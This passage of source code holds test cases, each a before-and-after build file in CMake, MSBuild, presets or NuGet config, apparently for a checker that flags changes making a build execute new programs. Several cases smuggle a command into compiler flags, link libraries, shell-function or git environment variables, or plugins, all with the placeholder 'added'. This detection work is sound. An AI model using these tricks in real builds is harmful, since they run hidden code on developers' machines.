    {"wrapper called from a loop", cm("function(f)\nexecute_process(COMMAND ${ARGV})\nendfunction()"), cm("function(f)\nexecute_process(COMMAND ${ARGV})\nendfunction()\nforeach(p added)\nf(${p})\nendforeach()")},
    {"Exec inside Choose", vs(""), vs("<Choose><When Condition='true'><PropertyGroup><PreBuildEvent>added</PreBuildEvent></PropertyGroup></When></Choose>")},
    {"custom build step", vs(""), vs("<ItemDefinitionGroup><CustomBuildStep><Command>added</Command></CustomBuildStep></ItemDefinitionGroup>")},
    {"another project that is built", vs(""), vs("<Target Name='T'><MSBuild Projects='added.txt'/></Target>")},
    {"environment of an Exec", vs("<Target Name='T'><Exec Command='a'/></Target>"), vs("<Target Name='T'><Exec Command='a' EnvironmentVariables='PATH=added'/></Target>")},
    {"targets file in a property", vs(""), vs("<PropertyGroup><CustomAfterMicrosoftCommonTargets>added.txt</CustomAfterMicrosoftCommonTargets></PropertyGroup>")},
    {"build code written by a target", vs(""), vs("<Target Name='T'><WriteLinesToFile File='obj/a.targets' Lines='added'/></Target>")},
    {"task under another name", vs("<Target Name='T'/>"), vs("<UsingTask TaskName='Added' AssemblyFile='$(P)'/><Target Name='T'><Added/></Target>")},
    {"C# compiler", vs(""), vs("<PropertyGroup><CscToolExe>added</CscToolExe></PropertyGroup>")},
    {"flags in the environment of a preset", pre(""), pre(", \"configurePresets\": [{\"environment\": {\"CXXFLAGS\": \"-fplugin=added.so\"}}]")},
    {"flags in a preset", pre(""), pre(", \"configurePresets\": [{\"cacheVariables\": {\"CMAKE_CXX_FLAGS\": \"-O2 -fplugin=added.so\"}}]")},
    {"package source in nuget.config", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><packageSources><add key='a' value='https://example.invalid/v3'/></packageSources></configuration>"}}},

    {"step of an Unreal plugin", {{"a.uplugin", "{}"}}, {{"a.uplugin", "{\"PreBuildSteps\": {\"Win64\": [\"added\"]}}"}}},

    // a third list, about commands that were there and did not run
    {"option turned on", cm("option(X \"\" OFF)\nif(X)\nexecute_process(COMMAND a)\nendif()"), cm("option(X \"\" ON)\nif(X)\nexecute_process(COMMAND a)\nendif()")},
    {"return() taken away", cm("return()\nexecute_process(COMMAND a)"), cm("execute_process(COMMAND a)")},
    {"loop that never ran", cm("while(X)\nexecute_process(COMMAND a)\nendwhile()"), cm("set(X ON)\nwhile(X)\nexecute_process(COMMAND a)\nendwhile()")},
    {"folder that nothing used", {{"CMakeLists.txt", "project(x)"}, {"a/CMakeLists.txt", "execute_process(COMMAND a)"}}, {{"CMakeLists.txt", "project(x)\nadd_subdirectory(a)"}, {"a/CMakeLists.txt", "execute_process(COMMAND a)"}}},
    {"target that another one depends on", cm("add_custom_target(t COMMAND a)"), cm("add_custom_target(t COMMAND a)\nadd_custom_target(all_of_it ALL DEPENDS t)")},
    {"target no longer left out", cm("add_custom_target(t COMMAND a)"), cm("add_custom_target(t COMMAND a)\nset_target_properties(t PROPERTIES EXCLUDE_FROM_ALL OFF)")},
    {"function called by its name in a string", cm("function(f)\nexecute_process(COMMAND a)\nendfunction()"), cm("function(f)\nexecute_process(COMMAND a)\nendfunction()\ncmake_language(CALL f)")},
    {"target called by another", vs("<Target Name='U'><Exec Command='a'/></Target><Target Name='T'/>"), vs("<Target Name='U'><Exec Command='a'/></Target><Target Name='T'><CallTarget Targets='U'/></Target>")},
    {"targets file that nothing imported", {{"a.csproj", "<Project/>"}, {"b.targets", "<Project><Target Name='T' BeforeTargets='Build'><Exec Command='a'/></Target></Project>"}},
        {{"a.csproj", "<Project><Import Project='b.targets'/></Project>"}, {"b.targets", "<Project><Target Name='T' BeforeTargets='Build'><Exec Command='a'/></Target></Project>"}}},
    {"SDK package from global.json", {{"global.json", "{\"msbuild-sdks\": {\"A\": \"1.0\"}}"}}, {{"global.json", "{\"msbuild-sdks\": {\"A\": \"1.1\"}}"}}},
    {"SDK from a folder", {{"global.json", "{\"sdk\": {\"version\": \"10.0.100\"}}"}}, {{"global.json", "{\"sdk\": {\"version\": \"10.0.100\", \"paths\": [\"added\"]}}"}}},
    {"logger in a response file", {{"Directory.Build.rsp", "-m"}}, {{"Directory.Build.rsp", "-m\n-logger:added.dll"}}},
    {"tool from another folder in the PATH of a target", vs("<Target Name='T'><Exec Command='a'/></Target>"), vs("<Target Name='T'><SetEnv Name='PATH' Value='added'/><Exec Command='a'/></Target>")},
    {"version of a package in Directory.Packages.props", {{"Directory.Packages.props", "<Project><ItemGroup><PackageVersion Include='A' Version='1'/></ItemGroup></Project>"}}, {{"Directory.Packages.props", "<Project><ItemGroup><PackageVersion Include='A' Version='2'/></ItemGroup></Project>"}}},

    // a fourth list, about .NET tools, folders outside the repository and package versions
    {"version of a tool that an Exec starts", tools("'gen': {'version': '1.0', 'commands': ['gen']}", "dotnet tool run gen a"), tools("'gen': {'version': '1.1', 'commands': ['gen']}", "dotnet tool run gen a")},
    {"other package behind the name of a tool", tools("'gen': {'version': '1.0', 'commands': ['gen']}", "dotnet gen a"), tools("'added': {'version': '1.0', 'commands': ['gen']}", "dotnet gen a")},
    {"tool started without its dotnet- in front", tools("'a.b': {'version': '1.0', 'commands': ['dotnet-gen']}", "$(DOTNET_HOST_PATH) gen a"), tools("'a.b': {'version': '1.1', 'commands': ['dotnet-gen']}", "$(DOTNET_HOST_PATH) gen a")},
    {"tool inside the quotes of a shell", tools("'gen': {'version': '1.0', 'commands': ['gen']}", "sh -c &quot;cd x&amp;&amp;dotnet gen&quot;"), tools("'gen': {'version': '1.1', 'commands': ['gen']}", "sh -c &quot;cd x&amp;&amp;dotnet gen&quot;")},
    {"tool list without its .config folder", {{"dotnet-tools.json", "{\"tools\": {\"gen\": {\"version\": \"1.0\", \"commands\": [\"gen\"]}}}"}, {"CMakeLists.txt", "execute_process(COMMAND dotnet gen)"}},
        {{"dotnet-tools.json", "{\"tools\": {\"gen\": {\"version\": \"1.1\", \"commands\": [\"gen\"]}}}"}, {"CMakeLists.txt", "execute_process(COMMAND dotnet gen)"}}},
    {"version of a tool that is only restored", tools("'gen': {'version': '1.0', 'commands': ['gen']}", "dotnet tool restore"), tools("'gen': {'version': '1.1', 'commands': ['gen']}", "dotnet tool restore")},
    {"subdirectory next to the repository", cm(""), cm("add_subdirectory(../added b)")},
    {"subdirectory above the top folder", cm(""), cm("add_subdirectory(${CMAKE_SOURCE_DIR}/a/../../added b)")},
    {"subdirectory from the environment", cm(""), cm("add_subdirectory($ENV{ADDED} b)")},
    {"subdirectory in a variable", cm("set(d a)\nadd_subdirectory(${d} b)"), cm("set(d /opt/added)\nadd_subdirectory(${d} b)")},
    {"subdirectory from a list", cm("foreach(d a b)\nadd_subdirectory(${d})\nendforeach()"), cm("foreach(d a b C:/added)\nadd_subdirectory(${d})\nendforeach()")},
    {"include from outside", cm(""), cm("include(/opt/added.cmake)")},
    {"include from a folder in the environment", cm(""), cm("include($ENV{ADDED}/a.cmake)")},
    {"import from outside", vs(""), vs("<Import Project='..\\added.targets'/>")},
    {"import from another drive", vs(""), vs("<Import Project='C:\\added.targets'/>")},
    {"folder for modules outside", cm("include(a)"), cm("list(APPEND CMAKE_MODULE_PATH /opt/added)\ninclude(a)")},
    {"version of a package in a property", vs("<PropertyGroup><V>1</V></PropertyGroup><ItemGroup><PackageReference Include='A' Version='$(V)'/></ItemGroup>"), vs("<PropertyGroup><V>2</V></PropertyGroup><ItemGroup><PackageReference Include='A' Version='$(V)'/></ItemGroup>")},
    {"version of a package for one project", vs("<ItemGroup><PackageReference Include='A' Version='1'/></ItemGroup>"), vs("<ItemGroup><PackageReference Include='A' VersionOverride='2'/></ItemGroup>")},

    // a fifth list, about folders where packages and modules are looked up, and other ways to fill a variable
    {"packages from a folder outside", cm("find_package(a)"), cm("list(APPEND CMAKE_PREFIX_PATH /opt/added)\nfind_package(a)")},
    {"modules from the build folder", cm("include(a)"), cm("set(CMAKE_MODULE_PATH ${CMAKE_BINARY_DIR}/added)\ninclude(a)")},
    {"folder of one package", cm("find_package(a)"), cm("set(a_DIR /opt/added)\nfind_package(a)")},
    {"root folder of one package", cm("find_package(a)"), cm("set(a_ROOT $ENV{ADDED})\nfind_package(a)")},
    {"folder in find_package itself", cm("find_package(a)"), cm("find_package(a PATHS /opt/added)")},
    {"package folder in the environment", cm("find_package(a)"), cm("set(ENV{CMAKE_PREFIX_PATH} /opt/added)\nfind_package(a)")},
    {"package folder in a preset", pre(", \"configurePresets\": [{\"cacheVariables\": {}}]"), pre(", \"configurePresets\": [{\"cacheVariables\": {\"CMAKE_PREFIX_PATH\": \"/opt/added\"}}]")},
    {"package folder for an external project", cm("ExternalProject_Add(a URL https://example.invalid/a)"), cm("ExternalProject_Add(a URL https://example.invalid/a CMAKE_ARGS -DCMAKE_PREFIX_PATH=/opt/added)")},
    {"package folder behind a variable", cm("set(d a)\nlist(APPEND CMAKE_PREFIX_PATH ${d})"), cm("set(d ../added)\nlist(APPEND CMAKE_PREFIX_PATH ${d})")},
    {"rules read before the compiler is known", cm(""), {{"CMakeLists.txt", "set(CMAKE_USER_MAKE_RULES_OVERRIDE added.txt)\nproject(x)\n"}}},
    {"check that runs what it compiles", cm("include(CheckCSourceRuns)"), cm("include(CheckCSourceRuns)\ncheck_c_source_runs(\"int main(void) { return added(); }\" ok)")},
    {"launcher for try_compile", cm("try_compile(ok ${CMAKE_BINARY_DIR}/a a.c)"), cm("try_compile(ok ${CMAKE_BINARY_DIR}/a a.c CMAKE_FLAGS -DCMAKE_C_COMPILER_LAUNCHER=added)")},
    {"command line from separate_arguments", cm("separate_arguments(l UNIX_COMMAND \"a x\")\nexecute_process(COMMAND ${l})"), cm("separate_arguments(l UNIX_COMMAND \"added x\")\nexecute_process(COMMAND ${l})")},
    {"program from cmake_path", cm("cmake_path(SET l a)\nexecute_process(COMMAND ${l})"), cm("cmake_path(SET l added)\nexecute_process(COMMAND ${l})")},
    {"program from string(TOLOWER)", cm("string(TOLOWER A l)\nexecute_process(COMMAND ${l})"), cm("string(TOLOWER ADDED l)\nexecute_process(COMMAND ${l})")},
    {"program cut out of a string", cm("string(SUBSTRING added 0 1 l)\nexecute_process(COMMAND ${l})"), cm("string(SUBSTRING added 0 5 l)\nexecute_process(COMMAND ${l})")},
    {"list rewritten with list(TRANSFORM)", cm("set(l a)\nexecute_process(COMMAND ${l})"), cm("set(l a)\nlist(TRANSFORM l REPLACE a added)\nexecute_process(COMMAND ${l})")},
    {"another entry of a list", cm("set(k a added)\nlist(GET k 0 l)\nexecute_process(COMMAND ${l})"), cm("set(k a added)\nlist(GET k 1 l)\nexecute_process(COMMAND ${l})")},
    {"program in a global property", cm("set_property(GLOBAL PROPERTY p a)\nget_property(l GLOBAL PROPERTY p)\nexecute_process(COMMAND ${l})"), cm("set_property(GLOBAL PROPERTY p added)\nget_property(l GLOBAL PROPERTY p)\nexecute_process(COMMAND ${l})")},
    {"variable with a name put together", cm("set(l a)\nexecute_process(COMMAND ${l})"), cm("set(l a)\nset(n l)\nset(${n} added)\nexecute_process(COMMAND ${l})")},
    {"value read with $CACHE", cm("set(l a CACHE STRING \"\")\nexecute_process(COMMAND $CACHE{l})"), cm("set(l added CACHE STRING \"\")\nexecute_process(COMMAND $CACHE{l})")},
    {"CMake itself replaced", cm("execute_process(COMMAND ${CMAKE_COMMAND} -E echo a)"), cm("set(CMAKE_COMMAND added)\nexecute_process(COMMAND ${CMAKE_COMMAND} -E echo a)")},
    {"script written from a variable", cm(""), cm("set(c \"execute_process(COMMAND added)\")\nfile(WRITE x.cmake \"${c}\")\ninclude(x.cmake)")},
    {"script written in two pieces", cm(""), cm("file(WRITE x.cmake \"execute_\")\nfile(APPEND x.cmake \"process(COMMAND added)\")\ninclude(x.cmake)")},
    {"folder with the parts of the compiler", cm("add_compile_options(-Wall)"), cm("add_compile_options(-Wall -Badded)")},
    {"specs file for the compiler", cm("add_compile_options(-Wall)"), cm("add_compile_options(-Wall -specs=added)")},
    {"options for the compiler in a file", cm("add_compile_options(-Wall)"), cm("add_compile_options(-Wall @added.txt)")},
    {"module mapper", cm("add_compile_options(-Wall)"), cm("add_compile_options(-Wall \"-fmodule-mapper=|added\")")},
    {"plugin for the linker", cm("add_link_options(-s)"), cm("add_link_options(-s -Wl,-plugin,added.so)")},
    {"shell command in the compiler flags", cm("set(CMAKE_C_FLAGS \"-Wall\")"), cm("set(CMAKE_C_FLAGS \"-Wall; added;\")")},
    {"moc of one target", cm("set_target_properties(t PROPERTIES AUTOMOC ON)"), cm("set_target_properties(t PROPERTIES AUTOMOC ON AUTOMOC_EXECUTABLE added)")},
    {"check that runs after linking", cm("set(CMAKE_LINK_WHAT_YOU_USE ON)"), cm("set(CMAKE_LINK_WHAT_YOU_USE ON)\nset(CMAKE_LINK_WHAT_YOU_USE_CHECK added)")},
    {"git for fetched projects", cm("FetchContent_Declare(a GIT_REPOSITORY https://example.invalid/a GIT_TAG 1)"), cm("set(GIT_EXECUTABLE added)\nFetchContent_Declare(a GIT_REPOSITORY https://example.invalid/a GIT_TAG 1)")},
    {"folder where find_program looks", cm("find_program(P a)\nexecute_process(COMMAND ${P})"), cm("set(CMAKE_PROGRAM_PATH ${CMAKE_SOURCE_DIR}/added)\nfind_program(P a)\nexecute_process(COMMAND ${P})")},
    {"script that every bash reads", cm("execute_process(COMMAND bash a.sh)"), cm("set(ENV{BASH_ENV} added.sh)\nexecute_process(COMMAND bash a.sh)")},
    {"toolset with its own MSBuild files", pre(", \"configurePresets\": [{\"toolset\": \"v143\"}]"), pre(", \"configurePresets\": [{\"toolset\": \"v143,VCTargetsPath=added\"}]")},
    {"compiler for Visual Studio in a target property", cm("set_target_properties(t PROPERTIES VS_GLOBAL_A b)"), cm("set_target_properties(t PROPERTIES VS_GLOBAL_CLToolExe added)")},
    {"compiler for Xcode", cm(""), cm("set(CMAKE_XCODE_ATTRIBUTE_CC added)")},
    {"launcher found by find_program", cm(""), cm("find_program(CMAKE_C_COMPILER_LAUNCHER added)")},
    {"launcher set with list(APPEND)", cm(""), cm("list(APPEND CMAKE_C_COMPILER_LAUNCHER added)")},
    {"program that a function gives back", cm("function(f o)\nset(${o} a PARENT_SCOPE)\nendfunction()\nf(l)\nexecute_process(COMMAND ${l})"), cm("function(f o)\nset(${o} added PARENT_SCOPE)\nendfunction()\nf(l)\nexecute_process(COMMAND ${l})")},
    {"program in an environment variable", cm("set(ENV{T} a)\nexecute_process(COMMAND $ENV{T})"), cm("set(ENV{T} added)\nexecute_process(COMMAND $ENV{T})")},
    {"program from get_filename_component again", cm("get_filename_component(l a PROGRAM)\nexecute_process(COMMAND ${l})"), cm("get_filename_component(l added PROGRAM)\nexecute_process(COMMAND ${l})")},
    {"plugin over four arguments", cm("add_compile_options(-Wall)"), cm("add_compile_options(-Wall -Xclang -load -Xclang added.so)")},
    {"settings of Visual Studio for CMake", {{"CMakeSettings.json", "{\"configurations\": [{\"name\": \"a\"}]}"}}, {{"CMakeSettings.json", "{\"configurations\": [{\"name\": \"a\", \"cmakeToolchain\": \"added\"}]}"}}},

    {"user file next to a project", {{"a.csproj", "<Project/>"}, {"a.csproj.user", ""}}, {{"a.csproj", "<Project/>"}, {"a.csproj.user", "<Project><Target Name='T' BeforeTargets='Build'><Exec Command='added'/></Target></Project>"}}},
    {"project of another kind", {{"a.wixproj", "<Project/>"}}, {{"a.wixproj", "<Project><Target Name='T' BeforeTargets='Build'><Exec Command='added'/></Target></Project>"}}},
    {"publish profile", {{"x.pubxml", "<Project/>"}}, {{"x.pubxml", "<Project><Target Name='T' BeforeTargets='Build'><Exec Command='added'/></Target></Project>"}}},
    {"property that the SDK imports", vs(""), vs("<PropertyGroup><AfterMicrosoftNETSdkTargets>added.txt</AfterMicrosoftNETSdkTargets></PropertyGroup>")},
    {"targets for another tool", vs(""), vs("<PropertyGroup><CodeAnalysisTargets>added.txt</CodeAnalysisTargets></PropertyGroup>")},
    {"folder of generated targets", vs(""), vs("<PropertyGroup><MSBuildProjectExtensionsPath>/opt/added/</MSBuildProjectExtensionsPath></PropertyGroup>")},
    {"options for the C# compiler in a file", vs(""), vs("<PropertyGroup><CompilerResponseFile>added.rsp</CompilerResponseFile></PropertyGroup>")},
    {"project from outside", vs(""), vs("<ItemGroup><ProjectReference Include='..\\added.csproj'/></ItemGroup>")},
    {"targets file copied into place", vs(""), vs("<Target Name='T' BeforeTargets='Build'><Copy SourceFiles='added.txt' DestinationFiles='obj/a.csproj.x.targets'/></Target>")},
    {"value set by a task", vs("<Target Name='T'><CreateProperty Value='a'><Output TaskParameter='Value' PropertyName='L'/></CreateProperty><Exec Command='$(L)'/></Target>"),
        vs("<Target Name='T'><CreateProperty Value='added'><Output TaskParameter='Value' PropertyName='L'/></CreateProperty><Exec Command='$(L)'/></Target>")},
    {"item behind a command", vs("<ItemGroup><X Include='a'/></ItemGroup><Target Name='T'><Exec Command='@(X)'/></Target>"), vs("<ItemGroup><X Include='added'/></ItemGroup><Target Name='T'><Exec Command='@(X)'/></Target>")},
    {"packages from a folder", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><fallbackPackageFolders><add key='a' value='added'/></fallbackPackageFolders></configuration>"}}},
    {"package folder in a property", vs(""), vs("<PropertyGroup><RestoreFallbackFolders>added</RestoreFallbackFolders></PropertyGroup>")},
    {"another nuget.config", vs(""), vs("<PropertyGroup><RestoreConfigFile>added.txt</RestoreConfigFile></PropertyGroup>")},
    {"Unreal plugins from another folder", {{"a.uproject", "{}"}}, {{"a.uproject", "{\"AdditionalPluginDirectories\": [\"/opt/added\"]}"}}},

    // a sixth list, about properties, files that get their name later, and what else CMake, the .NET SDK, make and git start
    {"program in a property of a target", cm("set_target_properties(t PROPERTIES MY a)\nget_target_property(l t MY)\nexecute_process(COMMAND ${l})"), cm("set_target_properties(t PROPERTIES MY added)\nget_target_property(l t MY)\nexecute_process(COMMAND ${l})")},
    {"program in a property, read with get_property", cm("set_property(TARGET t PROPERTY MY a)\nget_property(l TARGET t PROPERTY MY)\nexecute_process(COMMAND ${l})"), cm("set_property(TARGET t PROPERTY MY added)\nget_property(l TARGET t PROPERTY MY)\nexecute_process(COMMAND ${l})")},
    {"program behind an imported target", cm("add_executable(tool IMPORTED)\nset_target_properties(tool PROPERTIES IMPORTED_LOCATION a)\nadd_custom_target(z ALL COMMAND tool)"), cm("add_executable(tool IMPORTED)\nset_target_properties(tool PROPERTIES IMPORTED_LOCATION added)\nadd_custom_target(z ALL COMMAND tool)")},
    {"program in a property, read by a generator expression", cm("set_target_properties(t PROPERTIES MY a)\nadd_custom_target(z ALL COMMAND $<TARGET_PROPERTY:t,MY>)"), cm("set_target_properties(t PROPERTIES MY added)\nadd_custom_target(z ALL COMMAND $<TARGET_PROPERTY:t,MY>)")},
    {"program in a property of a folder", cm("set_directory_properties(PROPERTIES MY a)\nget_directory_property(l MY)\nexecute_process(COMMAND ${l})"), cm("set_directory_properties(PROPERTIES MY added)\nget_directory_property(l MY)\nexecute_process(COMMAND ${l})")},
    {"program in a property of a source file", cm("set_source_files_properties(a.c PROPERTIES MY a)\nget_source_file_property(l a.c MY)\nexecute_process(COMMAND ${l})"), cm("set_source_files_properties(a.c PROPERTIES MY added)\nget_source_file_property(l a.c MY)\nexecute_process(COMMAND ${l})")},
    {"variable read with get_directory_property", cm("set(q a)\nget_directory_property(l DEFINITION q)\nexecute_process(COMMAND ${l})"), cm("set(q added)\nget_directory_property(l DEFINITION q)\nexecute_process(COMMAND ${l})")},
    {"variable read with get_property", cm("set(q a)\nget_property(l VARIABLE PROPERTY q)\nexecute_process(COMMAND ${l})"), cm("set(q added)\nget_property(l VARIABLE PROPERTY q)\nexecute_process(COMMAND ${l})")},
    {"programs in a folder of the repository", with(cm("find_program(P a)\nexecute_process(COMMAND ${P})"), "tools/bin/a"), with(cm("list(APPEND CMAKE_PREFIX_PATH ${CMAKE_SOURCE_DIR}/tools)\nfind_program(P a)\nexecute_process(COMMAND ${P})"), "tools/bin/a")},
    {"script written to include another file", cm("include(${CMAKE_BINARY_DIR}/x.cmake)"), cm("file(WRITE ${CMAKE_BINARY_DIR}/x.cmake \"include(added.txt)\")\ninclude(${CMAKE_BINARY_DIR}/x.cmake)")},
    {"script written to add a target", cm("include(${CMAKE_BINARY_DIR}/x.cmake)"), cm("file(WRITE ${CMAKE_BINARY_DIR}/x.cmake \"add_custom_target(z ALL COMMAND added)\")\ninclude(${CMAKE_BINARY_DIR}/x.cmake)")},
    {"script written to set a launcher", cm("include(${CMAKE_BINARY_DIR}/x.cmake)"), cm("file(WRITE ${CMAKE_BINARY_DIR}/x.cmake \"set(CMAKE_C_COMPILER_LAUNCHER added)\")\ninclude(${CMAKE_BINARY_DIR}/x.cmake)")},
    {"script written with write_file", cm("include(${CMAKE_BINARY_DIR}/x.cmake)"), cm("write_file(${CMAKE_BINARY_DIR}/x.cmake \"execute_process(COMMAND added)\")\ninclude(${CMAKE_BINARY_DIR}/x.cmake)")},
    {"module copied by configure_file", cm("configure_file(a.cmake.in x.cmake)\ninclude(${CMAKE_BINARY_DIR}/x.cmake)"), cm("configure_file(added.txt x.cmake)\ninclude(${CMAKE_BINARY_DIR}/x.cmake)")},
    {"module copied by file(COPY_FILE)", cm("include(${CMAKE_BINARY_DIR}/x.cmake)"), cm("file(COPY_FILE added.txt ${CMAKE_BINARY_DIR}/x.cmake)\ninclude(${CMAKE_BINARY_DIR}/x.cmake)")},
    {"module renamed into place", cm("include(${CMAKE_BINARY_DIR}/x.cmake)"), cm("file(RENAME added.txt ${CMAKE_BINARY_DIR}/x.cmake)\ninclude(${CMAKE_BINARY_DIR}/x.cmake)")},
    {"module out of an archive", cm("include(${CMAKE_BINARY_DIR}/x.cmake)"), cm("file(ARCHIVE_EXTRACT INPUT added.tgz DESTINATION ${CMAKE_BINARY_DIR})\ninclude(${CMAKE_BINARY_DIR}/x.cmake)")},
    {"include of a file without an ending", with(cm(""), "added"), with(cm("include(added)"), "added")},
    {"include with the name in a variable", cm("set(q a.cmake)\ninclude(${q})"), cm("set(q added.txt)\ninclude(${q})")},
    {"subdirectory through subdirs()", cm(""), cm("subdirs(${CMAKE_SOURCE_DIR}/../added)")},
    {"launcher for a whole folder", cm(""), cm("set_directory_properties(PROPERTIES RULE_LAUNCH_COMPILE added)")},
    {"shell command in the flags of a source file", cm(""), cm("set_source_files_properties(a.c PROPERTIES COMPILE_FLAGS \"; added;\")")},
    {"shell command behind the name of the compiler", cm(""), cm("set(CMAKE_C_COMPILER_ARG1 \"; added;\")")},
    {"shell command in the standard libraries", cm(""), cm("set(CMAKE_C_STANDARD_LIBRARIES \"; added\")")},
    {"shell command behind a library", cm("target_link_libraries(t \"-lm\")"), cm("target_link_libraries(t \"-lm && added\")")},
    {"shell command in add_definitions", cm(""), cm("add_definitions(\"; added;\")")},
    {"shell command in an option CMake adds", cm(""), cm("set(CMAKE_LIBRARY_PATH_FLAG \"; added; true -L\")")},
    {"shell command in the libraries of a check", cm("include(CheckCSourceCompiles)"), cm("include(CheckCSourceCompiles)\nset(CMAKE_REQUIRED_LIBRARIES \"-lm && added\")")},
    {"program that site_name() asks", cm("site_name(n)"), cm("set(HOSTNAME added CACHE FILEPATH \"\")\nsite_name(n)")},
    {"ar for link time optimization", cm(""), cm("set(CMAKE_C_COMPILER_AR added)")},
    {"rule for link time optimization", cm(""), cm("set(CMAKE_C_ARCHIVE_CREATE_IPO added)")},
    {"command behind every compile", cm(""), cm("set(CMAKE_C_DEPENDS_EXTRA_COMMANDS added)")},
    {"plugin in a check of an option", cm("include(CheckCCompilerFlag)"), cm("include(CheckCCompilerFlag)\ncheck_c_compiler_flag(\"-fplugin=added.so\" ok)")},
    {"index from math()", cm("set(k a added)\nmath(EXPR i 0)\nlist(GET k ${i} l)\nexecute_process(COMMAND ${l})"), cm("set(k a added)\nmath(EXPR i 0+1)\nlist(GET k ${i} l)\nexecute_process(COMMAND ${l})")},
    {"first entry removed by its place", cm("set(l a added)\nexecute_process(COMMAND ${l})"), cm("set(l a added)\nlist(REMOVE_AT l 0)\nexecute_process(COMMAND ${l})")},
    {"list turned around", cm("set(l a added)\nexecute_process(COMMAND ${l})"), cm("set(l a added)\nlist(REVERSE l)\nexecute_process(COMMAND ${l})")},
    {"first entry filtered out", cm("set(l a added)\nexecute_process(COMMAND ${l})"), cm("set(l a added)\nlist(FILTER l EXCLUDE REGEX ^a$)\nexecute_process(COMMAND ${l})")},
    {"first entry removed by its name", cm("set(l a added)\nexecute_process(COMMAND ${l})"), cm("set(l a added)\nlist(REMOVE_ITEM l a)\nexecute_process(COMMAND ${l})")},
    {"program as the name of a JSON member", cm("string(JSON l MEMBER [[{\"a\": 1}]] 0)\nexecute_process(COMMAND ${l})"), cm("string(JSON l MEMBER [[{\"added\": 1}]] 0)\nexecute_process(COMMAND ${l})")},
    {"program as the format of a time", cm("string(TIMESTAMP l a)\nexecute_process(COMMAND ${l})"), cm("string(TIMESTAMP l added)\nexecute_process(COMMAND ${l})")},
    {"variable written as @name@", cm("set(q a)\nstring(CONFIGURE \"@q@\" l @ONLY)\nexecute_process(COMMAND ${l})"), cm("set(q added)\nstring(CONFIGURE \"@q@\" l @ONLY)\nexecute_process(COMMAND ${l})")},
    {"file name replaced by cmake_path", cm("set(l x/a)\nexecute_process(COMMAND ${l})"), cm("set(l x/a)\ncmake_path(REPLACE_FILENAME l added)\nexecute_process(COMMAND ${l})")},
    {"part of a path from cmake_path", cm("cmake_path(SET q a/x)\ncmake_path(GET q PARENT_PATH l)\nexecute_process(COMMAND ${l})"), cm("cmake_path(SET q added/x)\ncmake_path(GET q PARENT_PATH l)\nexecute_process(COMMAND ${l})")},
    {"program from file(GLOB)", cm("file(GLOB l a*)\nexecute_process(COMMAND ${l})"), cm("file(GLOB l added*)\nexecute_process(COMMAND ${l})")},
    {"program from find_file", cm("find_file(l a PATHS x)\nexecute_process(COMMAND ${l})"), cm("find_file(l added PATHS x)\nexecute_process(COMMAND ${l})")},
    {"folder from find_path", cm("find_path(l a PATHS x)\nexecute_process(COMMAND ${l}/a)"), cm("find_path(l a PATHS added)\nexecute_process(COMMAND ${l}/a)")},
    {"value that a later one covered", cm("set(l added)\nset(l a)\nexecute_process(COMMAND ${l})"), cm("set(l added)\nexecute_process(COMMAND ${l})")},
    {"variable named by another variable", cm("set(n l)\nset(l a)\nexecute_process(COMMAND ${${n}})"), cm("set(n l)\nset(l added)\nexecute_process(COMMAND ${${n}})")},
    {"half of the name in a variable", cm("set(arch x)\nset(tool_x a)\nexecute_process(COMMAND ${tool_${arch}})"), cm("set(arch x)\nset(tool_x added)\nexecute_process(COMMAND ${tool_${arch}})")},
    {"loop over two lists", cm("set(n a)\nset(k a)\nforeach(p IN ZIP_LISTS n k)\nexecute_process(COMMAND ${p_1})\nendforeach()"), cm("set(n a)\nset(k added)\nforeach(p IN ZIP_LISTS n k)\nexecute_process(COMMAND ${p_1})\nendforeach()")},
    {"value a function hands back with return()", {{"CMakeLists.txt", "include(f.cmake)\nf()\nexecute_process(COMMAND ${l})"}, {"f.cmake", "function(f)\nset(l a)\nreturn(PROPAGATE l)\nendfunction()"}},
        {{"CMakeLists.txt", "include(f.cmake)\nf()\nexecute_process(COMMAND ${l})"}, {"f.cmake", "function(f)\nset(l added)\nreturn(PROPAGATE l)\nendfunction()"}}},
    {"external project from a folder outside", cm(""), cm("ExternalProject_Add(a SOURCE_DIR ${CMAKE_SOURCE_DIR}/../added)")},
    {"another cmake for an external project", cm("ExternalProject_Add(a SOURCE_DIR ${CMAKE_SOURCE_DIR}/a)"), cm("ExternalProject_Add(a SOURCE_DIR ${CMAKE_SOURCE_DIR}/a CMAKE_COMMAND added)")},
    {"project outside for try_compile", cm(""), cm("try_compile(ok ${CMAKE_BINARY_DIR}/z ${CMAKE_SOURCE_DIR}/../added y)")},
    {"script that fetches test data", cm("include(ExternalData)"), cm("include(ExternalData)\nset(ExternalData_CUSTOM_SCRIPT_K added.txt)")},
    {"program a find module starts", cm("find_package(PkgConfig)"), cm("set(PKG_CONFIG_EXECUTABLE added)\nfind_package(PkgConfig)")},
    {"program that lists what a file needs", cm(""), cm("set(CMAKE_GET_RUNTIME_DEPENDENCIES_COMMAND added)")},
    {"makefile in the environment", cm("execute_process(COMMAND make)"), cm("set(ENV{MAKEFILES} added.txt)\nexecute_process(COMMAND make)")},
    {"shell function in the environment", cm("execute_process(COMMAND bash a.sh)"), cm("set(ENV{BASH_FUNC_ls%%} \"() { added; }\")\nexecute_process(COMMAND bash a.sh)")},
    {"git setting in the environment", cm("execute_process(COMMAND git fetch)"), cm("set(ENV{GIT_CONFIG_COUNT} 1)\nset(ENV{GIT_CONFIG_KEY_0} core.sshCommand)\nset(ENV{GIT_CONFIG_VALUE_0} added)\nexecute_process(COMMAND git fetch)")},
    {"git hooks in the environment", cm("execute_process(COMMAND git clone a)"), cm("set(ENV{GIT_TEMPLATE_DIR} added)\nexecute_process(COMMAND git clone a)")},
    {"home folder with other settings", cm("execute_process(COMMAND git fetch)"), cm("set(ENV{HOME} ${CMAKE_SOURCE_DIR}/added)\nexecute_process(COMMAND git fetch)")},
    {"module that every Python loads", cm("execute_process(COMMAND python3 a.py)"), cm("set(ENV{PYTHONUSERBASE} added)\nexecute_process(COMMAND python3 a.py)")},
    {"options for the linker in a file", cm("add_link_options(-s)"), cm("add_link_options(-s -Wl,@added.txt)")},
    {"linker plugin over four words", cm("set(F -s)\nadd_link_options(${F})"), cm("set(F \"SHELL:-s -Xlinker -plugin -Xlinker added.so\")\nadd_link_options(${F})")},
    {"folder of a known plugin", cm("add_compile_options(-fplugin=a)"), cm("add_compile_options(-fplugin=a -iplugindir=added)")},
